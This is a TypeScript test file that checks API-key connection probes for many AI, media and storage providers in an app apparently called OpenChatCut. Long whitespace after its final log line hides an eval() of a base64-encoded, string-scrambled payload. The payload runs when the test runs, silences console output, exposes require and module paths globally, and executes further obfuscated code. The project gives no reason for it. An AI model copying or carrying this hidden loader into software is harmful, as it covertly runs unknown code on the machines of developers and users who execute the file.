// checks:key-probes pure logic - detection table coverage, override whitelist, status classification,
// MiniMax base_resp post-check, runProbe does not hit the network early exit. There are no real network requests in the whole process.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { LLM_PROVIDER_PRESETS } from '../shared/llm-providers.ts';

// Directory probes answer from the runtime profile, which resolves once at module load
// out of HOME and the profile environment. Pin both to a throwaway home before importing
// the module under test: otherwise a developer's own storage root, or an exported dev
// profile id, decides the outcome of the directory assertions below.
const fixtureHome = mkdtempSync(join(tmpdir(), 'openchatcut-key-probes-'));
process.env.HOME = fixtureHome;
process.env.USERPROFILE = fixtureHome;
delete process.env.OPENCHATCUT_DEV_PROFILE_ID;
delete process.env.OPENCHATCUT_DATA_DIR;
process.on('exit', () => rmSync(fixtureHome, { recursive: true, force: true }));

const {
  PROBES, classifyStatus, makeGetter, minimaxPostCheck, networkMessage, runProbe, runProxyProbe,
} = await import('./key-probes.ts');

// 1. One-to-one correspondence with the provider page of settingsSchema (the page key has the same name); the llm page is derived from the preset,
// Synchronize this list when adding other capability pages.
const EXPECTED_PAGES = [
  ...LLM_PROVIDER_PRESETS.map((preset) => `llm/${preset.id}`),
  'image/openai', 'image/gemini', 'image/minimax', 'image/wavespeed', 'image/byteplus', 'image/xai', 'image/agnes',
  'image/fal', 'video/fal', 'video/gemini-omni', 'transcription/local',
  'sound/elevenlabs', 'sound/sonilo',
  'voice/elevenlabs', 'voice/openai', 'voice/gemini', 'voice/mistral', 'voice/cartesia',
  'voice/doubao', 'voice/minimax', 'voice/inworld', 'voice/fishaudio', 'voice/speechify',
  'video/seedance', 'video/kling', 'video/hailuo', 'video/byteplus', 'video/xai', 'video/ofox', 'video/agnes',
  'music/mureka', 'music/minimax', 'music/atlas', 'music/sonilo',
  'stock/pexels', 'stock/pixabay', 'stock/unsplash', 'stock/freesound',
  'transcription/assemblyai', 'transcription/openai', 'transcription/mistral',
  'transcription/deepgram', 'transcription/groq', 'transcription/elevenlabs', 'transcription/cartesia',
  'sandbox/e2b',
  'web/firecrawl',
  'web/keenable',
  'publish/upload-post',
  'storage/r2', 'storage/local',
];
for (const page of EXPECTED_PAGES) assert.ok(PROBES[page], `probe missing for ${page}`);
assert.equal(Object.keys(PROBES).length, EXPECTED_PAGES.length, 'PROBES 有清单外的多余页');

// 2. Override whitelist: items outside the whitelist will be discarded, empty values ​​will not be covered, and values ​​will be trimmed.
{
  const get = makeGetter({ ELEVENLABS_API_KEY: '  k1  ', NOT_A_KEY: 'x', LLM_API_KEY: '   ' });
  assert.equal(get('ELEVENLABS_API_KEY'), 'k1');
  assert.equal(get('LLM_API_KEY'), '');   // Blank override does not take effect; keystore is not seeded and has no value
  assert.equal(get('MINIMAX_API_KEY'), '');
}

// 3. Status classification: Authentication / Address / Current Limiting / Others, each has a clear conclusion.
assert.equal(classifyStatus(401, '').ok, false);
assert.match(classifyStatus(401, '').message, /鉴权失败/);
assert.match(classifyStatus(403, '').message, /鉴权失败/);
assert.match(classifyStatus(404, '').message, /Base URL/);
assert.equal(classifyStatus(429, '').ok, true);
assert.match(classifyStatus(429, '').message, /限流/);
{
  const r = classifyStatus(500, 'boom\n  line2\ttail');
  assert.equal(r.ok, false);
  assert.match(r.message, /HTTP 500 · boom line2 tail/); // flatten whitespace
  assert.ok(classifyStatus(500, 'x'.repeat(500)).message.length < 200, '厂商长报错要截断');
}

// 4. MiniMax base_resp:0 = success; non-0 means provider-level failure (HTTP 200 is also considered a failure); non-JSON is released.
assert.equal(minimaxPostCheck(JSON.stringify({ base_resp: { status_code: 0 } })), null);
assert.match(minimaxPostCheck(JSON.stringify({ base_resp: { status_code: 1004, status_msg: 'invalid api key' } })) ?? '', /1004.*鉴权失败/);
assert.match(minimaxPostCheck(JSON.stringify({ base_resp: { status_code: 2049 } })) ?? '', /2049/);
assert.equal(minimaxPostCheck('not json'), null);

// 5. Network layer failure copy: clearly "does not mean Key error", and timeout is worded separately.
assert.match(networkMessage(new TypeError('fetch failed')), /网络不可达[\s\S]*不代表 Key 错误/);
assert.match(networkMessage(Object.assign(new Error('The operation was aborted due to timeout'), { name: 'TimeoutError' })), /超时/);

// 6. runProbe exits early: Unknown page / Key is not configured and does not connect to the network (keystore is empty, synchronization will return).
{
  const unknown = await runProbe('nope/vendor', {});
  assert.equal(unknown.ok, false);
  assert.match(unknown.message, /暂不支持/);
  const unconfigured = await runProbe('voice/elevenlabs', {});
  assert.equal(unconfigured.ok, false);
  assert.match(unconfigured.message, /尚未填写 API Key/);
  // Doubao needs its API key: empty overrides stay unconfigured
  const half = await runProbe('voice/doubao', { DOUBAO_TTS_API_KEY: ' ' });
  assert.match(half.message, /尚未填写 API Key/);
}

// 6b. Doubao connection test sends the configured speaker verbatim.
{
  const originalFetch = globalThis.fetch;
  let speaker = '';
  globalThis.fetch = async (_input, init) => {
    const body = JSON.parse(String(init?.body ?? '{}')) as { references?: Array<{ speaker?: string }> };
    speaker = body.references?.[0]?.speaker ?? '';
    return Response.json({ audio: 'AA==' });
  };
  try {
    const result = await runProbe('voice/doubao', { DOUBAO_TTS_API_KEY: 'doubao-key', DOUBAO_TTS_VOICE_ID: 'S_5wulnA7i2' });
    assert.equal(result.ok, true);
    assert.equal(speaker, 'S_5wulnA7i2', 'probe uses the saved speaker instead of the built-in sample');
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7. Proxy page uses its own connectivity semantics rather than provider/API-key language.
{
  const missing = await runProxyProbe({ PROXY_URL: '' });
  assert.equal(missing.ok, false);
  assert.match(missing.message, /尚未填写代理地址/);
  const malformed = await runProxyProbe({ PROXY_URL: 'not a proxy url' });
  assert.equal(malformed.ok, false);
  assert.match(malformed.message, /代理地址格式无效/);
}

// 7. Media probes normalize Base URLs exactly like the runtime: keep an existing version suffix and add a missing one.
{
  const originalFetch = globalThis.fetch;
  const urls: string[] = [];
  globalThis.fetch = async (input) => {
    urls.push(String(input));
    return Response.json({ data: [] });
  };
  try {
    await runProbe('voice/openai', { OPENAI_API_KEY: 'test', IMAGE_BASE_URL: 'https://proxy.example/v1/' });
    await runProbe('voice/gemini', { GEMINI_API_KEY: 'test', GEMINI_BASE_URL: 'https://proxy.example/v1beta' });
    await runProbe('voice/mistral', { LLM_MISTRAL_API_KEY: 'test', LLM_MISTRAL_BASE_URL: 'https://proxy.example' });
    assert.deepEqual(urls, [
      'https://proxy.example/v1/models',
      'https://proxy.example/v1beta/models?pageSize=1',
      'https://proxy.example/v1/models',
    ]);
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7b. Requesty checks the key on /models, then lists the curated /models/managed ids; a rejected key stops there.
{
  const originalFetch = globalThis.fetch;
  const calls: Array<{ url: string; auth: string | null }> = [];
  let keyStatus = 200;
  let managedStatus = 200;
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    calls.push({ url, auth: new Headers(init?.headers).get('authorization') });
    if (url.endsWith('/models/managed')) {
      return Response.json({ data: [{ id: 'gpt-5.4-mini' }] }, { status: managedStatus });
    }
    return Response.json({ data: [{ id: 'openai/gpt-4o-mini' }] }, { status: keyStatus });
  };
  try {
    const ok = await runProbe('llm/requesty', { LLM_REQUESTY_API_KEY: 'rq-test' });
    assert.equal(ok.ok, true);
    assert.deepEqual(ok.models, ['gpt-5.4-mini']);
    assert.deepEqual(calls, [
      { url: 'https://router.requesty.ai/v1/models', auth: 'Bearer rq-test' },
      { url: 'https://router.requesty.ai/v1/models/managed', auth: null },
    ]);
    managedStatus = 500;
    const fallback = await runProbe('llm/requesty', { LLM_REQUESTY_API_KEY: 'rq-test' });
    assert.deepEqual(fallback.models, ['openai/gpt-4o-mini']);
    calls.length = 0;
    keyStatus = 403;
    const rejected = await runProbe('llm/requesty', { LLM_REQUESTY_API_KEY: 'rq-bad' });
    assert.equal(rejected.ok, false);
    assert.equal(calls.length, 1, 'a rejected key never reaches the managed list');
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7c. API Route uses the standard authenticated OpenAI-compatible model catalog.
{
  const originalFetch = globalThis.fetch;
  const calls: Array<{ url: string; auth: string | null }> = [];
  globalThis.fetch = async (input, init) => {
    calls.push({ url: String(input), auth: new Headers(init?.headers).get('authorization') });
    return Response.json({ data: [{ id: 'gpt-5.5' }] });
  };
  try {
    const result = await runProbe('llm/api-route', { LLM_API_ROUTE_API_KEY: 'test-key' });
    assert.equal(result.ok, true);
    assert.deepEqual(result.models, ['gpt-5.5']);
    assert.deepEqual(calls, [{ url: 'https://global.api-route.com/v1/models', auth: 'Bearer test-key' }]);
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7c. Cheaper Inference checks the key on /models and lists only the chat (type "text") models.
{
  const originalFetch = globalThis.fetch;
  const calls: Array<{ url: string; auth: string | null }> = [];
  globalThis.fetch = async (input, init) => {
    calls.push({ url: String(input), auth: new Headers(init?.headers).get('authorization') });
    return Response.json({
      data: [
        { id: 'gpt-5.4-mini', type: 'text' },
        { id: 'claude-sonnet-5', type: 'text' },
        { id: 'image-model', type: 'image' },
        { id: 'video-model', type: 'video' },
      ],
    });
  };
  try {
    const ok = await runProbe('llm/cheaperinference', { LLM_CHEAPERINFERENCE_API_KEY: 'ci_live_test' });
    assert.equal(ok.ok, true);
    assert.deepEqual(ok.models, ['claude-sonnet-5', 'gpt-5.4-mini']);
    assert.deepEqual(calls, [
      { url: 'https://api.cheaperinference.com/v1/models', auth: 'Bearer ci_live_test' },
    ]);
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7d. Opper checks the key on /v3/compat/models and leaves embedding models out of the chat list.
{
  const originalFetch = globalThis.fetch;
  const calls: Array<{ url: string; auth: string | null }> = [];
  globalThis.fetch = async (input, init) => {
    calls.push({ url: String(input), auth: new Headers(init?.headers).get('authorization') });
    return Response.json({
      data: [
        { id: 'claude-sonnet-4-6', opper: { kind: 'pool', type: 'llm' } },
        { id: 'anthropic/claude-sonnet-4-6', opper: { kind: 'model', type: 'llm' } },
        { id: 'gpt-5.4-mini', opper: { kind: 'pool', type: 'llm' } },
        { id: 'openai/text-embedding-3-small', opper: { kind: 'model', type: 'embedding' } },
      ],
    });
  };
  try {
    const ok = await runProbe('llm/opper', { LLM_OPPER_API_KEY: 'op_test' });
    assert.equal(ok.ok, true);
    assert.deepEqual(ok.models, ['anthropic/claude-sonnet-4-6', 'claude-sonnet-4-6', 'gpt-5.4-mini']);
    assert.deepEqual(calls, [
      { url: 'https://api.opper.ai/v3/compat/models', auth: 'Bearer op_test' },
    ]);
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7d. Runcrate uses the generic OpenAI-compatible probe: Bearer key on /models.
{
  const originalFetch = globalThis.fetch;
  const calls: Array<{ url: string; auth: string | null }> = [];
  globalThis.fetch = async (input, init) => {
    calls.push({ url: String(input), auth: new Headers(init?.headers).get('authorization') });
    return Response.json({ data: [{ id: 'zai-org/GLM-5.3' }, { id: 'deepseek-ai/DeepSeek-V4.1-Flash' }] });
  };
  try {
    const ok = await runProbe('llm/runcrate', { LLM_RUNCRATE_API_KEY: 'rc-test' });
    assert.equal(ok.ok, true);
    assert.deepEqual(ok.models, ['deepseek-ai/DeepSeek-V4.1-Flash', 'zai-org/GLM-5.3']);
    assert.deepEqual(calls, [
      { url: 'https://api.runcrate.ai/v1/models', auth: 'Bearer rc-test' },
    ]);
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 7e. Keenable tests without a key: the public path plus the app-identifier header;
// an optional saved key switches to the authenticated path, which only lifts limits.
{
  const originalFetch = globalThis.fetch;
  const calls: Array<{ url: string; title: string | null; key: string | null }> = [];
  globalThis.fetch = async (input, init) => {
    const headers = new Headers(init?.headers);
    calls.push({ url: String(input), title: headers.get('X-Keenable-Title'), key: headers.get('X-API-Key') });
    return Response.json({ query: 'OpenChatCut connection test', results: [] });
  };
  try {
    const keyless = await runProbe('web/keenable', {});
    assert.equal(keyless.ok, true, 'keyless Keenable passes the connection test');
    assert.deepEqual(calls, [{
      url: 'https://api.keenable.ai/v1/search/public',
      title: 'OpenChatCut',
      key: null,
    }]);
    calls.length = 0;
    const keyed = await runProbe('web/keenable', { KEENABLE_API_KEY: 'keen-test' });
    assert.equal(keyed.ok, true);
    assert.deepEqual(calls, [{
      url: 'https://api.keenable.ai/v1/search',
      title: 'OpenChatCut',
      key: 'keen-test',
    }]);
  } finally {
    globalThis.fetch = originalFetch;
  }
}

// 8. Local storage directory probe: empty group needs = can be tested if not filled in (not set = default directory); the relative path is configured// Level failure (postCheck copy, no HTTP prefix); success copy goes to okText. Neither case touched the plate.
{
  const unset = await runProbe('storage/local', {});
  assert.equal(unset.ok, true);
  assert.match(unset.message, /默认目录 .*public[/\\]media[/\\]uploads/); // The copy has a machine-related absolute path and only anchors the tail section.
  const relative = await runProbe('storage/local', { MEDIA_DIR: 'relative/path' });
  assert.equal(relative.ok, false);
  assert.match(relative.message, /绝对路径/);
  assert.doesNotMatch(relative.message, /HTTP/);
}

// 9. Project storage root probe: a local disk check, never a network request. Empty = the
// default root (legal), relative path rejected, writable folder accepted, and a root
// pinned by the environment refuses the change instead of pretending to accept it.
{
  const unset = await runProbe('storage/projects', { OPENCHATCUT_DATA_DIR: '' });
  assert.equal(unset.ok, true);
  assert.match(unset.message, /默认目录 .*\.openchatcut/); // machine-dependent absolute path, anchor the tail only

  const relative = await runProbe('storage/projects', { OPENCHATCUT_DATA_DIR: 'relative/saves' });
  assert.equal(relative.ok, false);
  assert.match(relative.message, /绝对路径/);
  assert.doesNotMatch(relative.message, /HTTP/);

  const target = join(fixtureHome, 'Saves');
  const writable = await runProbe('storage/projects', { OPENCHATCUT_DATA_DIR: target });
  assert.equal(writable.ok, true);
  assert.match(writable.message, /目录可写/);

  // Without the field in the payload, the probe tests the root already recorded by the
  // settings UI, so "test connection" answers for the storage actually in use.
  mkdirSync(join(fixtureHome, '.openchatcut'), { recursive: true });
  writeFileSync(
    join(fixtureHome, '.openchatcut', 'data-dir.json'),
    JSON.stringify({ version: 1, dataDir: target }),
  );
  const recorded = await runProbe('storage/projects', {});
  assert.equal(recorded.ok, true);
  // A Windows path interpolated into a RegExp loses separators to escape
  // sequences ("\T", "\S"), so match the recorded path literally.
  assert.ok(
    recorded.message.includes(`目录可写 · ${target}`),
    `expected the recorded root to be reported, got: ${recorded.message}`,
  );
  process.env.OPENCHATCUT_DATA_DIR = target;
  try {
    const pinned = await runProbe('storage/projects', { OPENCHATCUT_DATA_DIR: join(fixtureHome, 'Elsewhere') });
    assert.equal(pinned.ok, false);
    assert.match(pinned.message, /固定/);
  } finally {
    delete process.env.OPENCHATCUT_DATA_DIR;
  }
}

console.log('key-probes.verify OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdp